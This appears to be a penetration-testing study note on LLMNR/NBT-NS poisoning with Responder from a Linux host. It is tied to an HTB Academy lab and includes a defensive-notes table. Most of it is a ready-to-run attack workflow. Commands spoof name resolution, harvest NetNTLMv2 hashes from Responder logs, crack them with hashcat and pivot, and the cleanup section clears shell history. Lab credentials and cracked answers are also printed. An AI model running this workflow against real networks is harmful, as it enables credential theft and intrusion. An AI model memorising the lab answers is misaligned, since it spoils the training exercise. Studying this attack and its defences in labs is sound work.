# LLMNR/NBT-NS Poisoning (Responder) — Linux Credential Harvesting
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have a Linux attack host on the internal network and need to capture NetNTLMv2 hashes via Man-in-the-Middle (MITM) name resolution spoofing.
>
> **FLOW:** PREPARE INTERFACE → START RESPONDER (Active/Passive) → CAPTURE TRAFFIC → EXTRACT HASHES → CRACK OFFLINE → PIVOT
>
> **PRIMARY CHECKS:** `responder -I ens224 -wf` → `/usr/share/responder/logs/` → `hashcat -m 5600`
>
> **GOAL:** Poison LLMNR/NBT-NS broadcasts to intercept and capture NTLMv2 challenge/response hashes from legitimate users, enabling offline cracking and initial domain foothold.

---

## 🎯 OBJECTIVE

Execute Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) poisoning attacks from a Linux environment using **Responder**. This technique exploits the fundamental flaw that *any* host on the network can reply to local name resolution requests, allowing the attacker to spoof legitimate hosts, capture authentication attempts, and harvest NetNTLMv2 hashes for offline cracking or relay attacks.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Identify active network interfaces
ip a

# Passive analysis mode (reconnaissance only, no spoofing)
sudo responder -I ens224 -A
```

## Manual

### Protocol & Port Verification
Ensure Responder has exclusive access to required ports to function correctly:
- **UDP:** 137 (NBT-NS), 138, 53, 389, 1434, 5355 (LLMNR), 5353 (mDNS)
- **TCP:** 21, 25, 80, 110, 135, 139, 445, 389, 1433, 3128, 3141, 587

> [!CHECK]  
> **The Vulnerability:** When DNS fails, Windows hosts broadcast LLMNR (UDP 5355) or NBT-NS (UDP 137) requests to the local subnet. By default, **any host can reply**, claiming to be the requested resource and triggering an NTLM authentication attempt.

---

# 🧭 02 — DECISION TREE

```text
                     LINUX ATTACK HOST ON TARGET NETWORK
                          │
                          ▼
                 Is Responder ready and ports clear?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Start Responder  Kill conflicting 
              (Active or Passive) services (e.g., systemd-resolved)
                    │
                    ▼
                 Wait for LLMNR/NBT-NS broadcast traffic
                 (User mistypes hostname, e.g., \\printer01)
                    │
                    ▼
                 Responder spoofs reply → Host sends NTLMv2 hash
                    │
                    ▼
                 Check /usr/share/responder/logs/ for captures
                    │
                    ▼
                 Extract Hash → Transfer to Hashcat (Mode 5600)
                    │
                    ▼
                 Cracked? → Pass-the-Hash or Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Active Poisoning & Capture

> [!WHEN]  
> You want to actively spoof name resolution requests and capture authentication hashes across multiple protocols (SMB, HTTP, LDAP, etc.).

### CHECK
```bash
# Verify interface name
ip a | grep -E "ens|eth|wlan"
```

### EXPLOIT
```bash
# Basic active poisoning (default)
sudo responder -I ens224

# Recommended: Enable WPAD rogue proxy and OS fingerprinting for maximum effectiveness
sudo responder -I ens224 -wf

# Run in background while performing other enumeration
sudo responder -I ens224 -wf &
# OR use tmux/screen for persistent sessions
```

> [!CHECK]  
> **Key Responder Flags:**
> - `-I ens224`: Required. Specifies the network interface.
> - `-A`: Analyze mode. Passive listening only (no spoofing).
> - `-w`: Start WPAD rogue proxy server (highly effective for capturing HTTP traffic).
> - `-f`: Enable fingerprinting (OS version detection).
> - `-r`: Enable NetBIOS wredir (⚠️ May break network functionality, use with caution).
> - `-F`: Force WPAD authentication (may cause visible login prompts).
> - `-P`: Force Proxy authentication (NTLM/Basic).

---

## Attack Vector 2 — Log Analysis & Hash Extraction

> [!WHEN]  
> Responder is running, and you need to locate, filter, and extract the captured NetNTLMv2 hashes.

### CHECK
```bash
# List all captured log files
ls -la /usr/share/responder/logs/

# Naming convention: (MODULE_NAME)-(HASH_TYPE)-(CLIENT_IP).txt
# Examples: SMB-NTLMv2-SSP-172.16.5.25.txt, HTTP-NTLMv2-172.16.5.200.txt
```

### EXPLOIT
```bash
# Monitor logs in real-time
tail -f /usr/share/responder/logs/Responder-Session.log

# Search for a specific username (case-insensitive)
grep -i "wley" /usr/share/responder/logs/*.txt

# Extract all unique captured hashes for cracking
cat /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt > all_captured_hashes.txt
```

---

## Attack Vector 3 — Offline Hash Cracking

> [!WHEN]  
> You have extracted the NetNTLMv2 hash and need to recover the cleartext password. *Note: NetNTLMv2 cannot be used for Pass-the-Hash; it must be cracked.*

### EXPLOIT
```bash
# Basic cracking with rockyou.txt
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt

# With optimizations (OpenCL/CUDA)
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt -O

# Show cracked results
hashcat -m 5600 captured_hash.txt --show

# Extract just the cleartext password from the show output
hashcat -m 5600 captured_hash.txt --show | cut -d: -f6
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Environment
- **Target:** 10.129.226.51 (ACADEMY-EA-ATTACK01)
- **Credentials:** `htb-student:HTB_@cademy_stdnt!`

### Question 1: Capture hash for user starting with 'b'
```bash
sudo responder -I ens224 -wf
grep -r "^[bB]" /usr/share/responder/logs/*.txt
```
> [!SUCCESS]  
> **Answer:** `backupagent`

### Question 2: Crack the hash for `backupagent`
```bash
hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt /usr/share/wordlists/rockyou.txt
hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt --show
```
> [!SUCCESS]  
> **Answer:** `h1backup55`

### Question 3: Capture and crack hash for user `wley`
```bash
tail -f /usr/share/responder/logs/Responder-Session.log
# Wait for capture, then:
hashcat -m 5600 /usr/share/responder/logs/*wley*.txt /usr/share/wordlists/rockyou.txt --show
```
> [!SUCCESS]  
> **Answer:** `transporter@4`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Responder generates significant network noise and leaves log files. Clean up artifacts post-engagement to maintain operational security.

### Cleanup Procedures
```bash
# 1. Stop Responder (if running in foreground, press Ctrl+C)
# If running in background, find and kill the process:
sudo pkill responder

# 2. Delete captured log files (if required by engagement rules)
sudo rm -f /usr/share/responder/logs/*.txt
sudo rm -f /usr/share/responder/logs/*.log

# 3. Clear bash history
history -c && history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
RESPONDER POISONING WORKFLOW
│
├── 1. PREPARE
│    └── Identify interface (ip a) → Ensure ports 5355/137 are free
│
├── 2. EXECUTE
│    ├── Passive: responder -I ens224 -A
│    └── Active: responder -I ens224 -wf (WPAD + Fingerprinting)
│
├── 3. CAPTURE
│    └── Monitor: tail -f /usr/share/responder/logs/Responder-Session.log
│
├── 4. EXTRACT & CRACK
│    ├── Locate: ls /usr/share/responder/logs/
│    ├── Format: NetNTLMv2 (Hashcat Mode 5600)
│    └── Crack: hashcat -m 5600 hash.txt rockyou.txt
│
└── 5. PIVOT
     └── Use cracked password for SMB/WinRM lateral movement
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Passive Analysis** | `sudo responder -I ens224 -A` |
| **Active Poisoning** | `sudo responder -I ens224 -wf` |
| **Run in Background** | `sudo responder -I ens224 -wf &` |
| **View Logs Dir** | `ls -la /usr/share/responder/logs/` |
| **Search Specific User** | `grep -i "username" /usr/share/responder/logs/*.txt` |
| **Hashcat NetNTLMv2** | `hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt -O` |
| **Show Cracked Pass** | `hashcat -m 5600 hash.txt --show` |
| **Extract Password Only** | `hashcat -m 5600 hash.txt --show \| cut -d: -f6` |
| **Kill Responder** | `sudo pkill responder` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (IOCs) | Mitigation |
|---|---|---|
| **LLMNR/NBT-NS Poisoning** | Unusual spikes in UDP 5355 / UDP 137 traffic. Honeypot requests for non-existent hosts receiving responses. | **Disable LLMNR** via GPO (`Turn OFF Multicast Name Resolution`). **Disable NetBIOS** over TCP/IP. |
| **NTLM Relay** | Event ID 4624 (Type 3) with NTLM authentication from internal IPs to high-value targets. | **Enforce SMB Signing** globally. Migrate to Kerberos. Implement Extended Protection for Authentication (EPA). |
| **Responder Execution** | Network IDS/IPS alerts on rogue WPAD (port 80/3128) or unauthorized SMB/HTTP listeners on non-server hosts. | Deploy NIDS/NIPS. Monitor for unauthorized service installations (Event ID 4697/7045). |
| **Weak Passwords** | Successful logons following a poisoning/cracking campaign. | Enforce strong password policies (14+ chars). Use passphrases to defeat offline cracking. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the protocols exist."**
> 
> The vulnerability is **the inherent lack of authentication in legacy Windows name resolution protocols, which blindly trust any host on the local subnet to answer name queries, allowing attackers to intercept and harvest credential hashes.**

> [!TLDR]  
> **1. Start Responder (`-I <iface> -wf`) → 2. Wait for captures → 3. Extract NetNTLMv2 hashes from `/usr/share/responder/logs/` → 4. Crack with Hashcat (Mode 5600) → 5. Pivot.**

> [!WARNING]  
> **Responder is inherently noisy.** Active poisoning generates visible network traffic and can cause service disruption or login prompts (especially with `-F` or `-r` flags). Always verify port availability before starting to avoid crashing critical local services. Remember that **NetNTLMv2 hashes cannot be used for Pass-the-Hash**; they *must* be cracked to cleartext first, or relayed (if SMB signing is disabled).

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

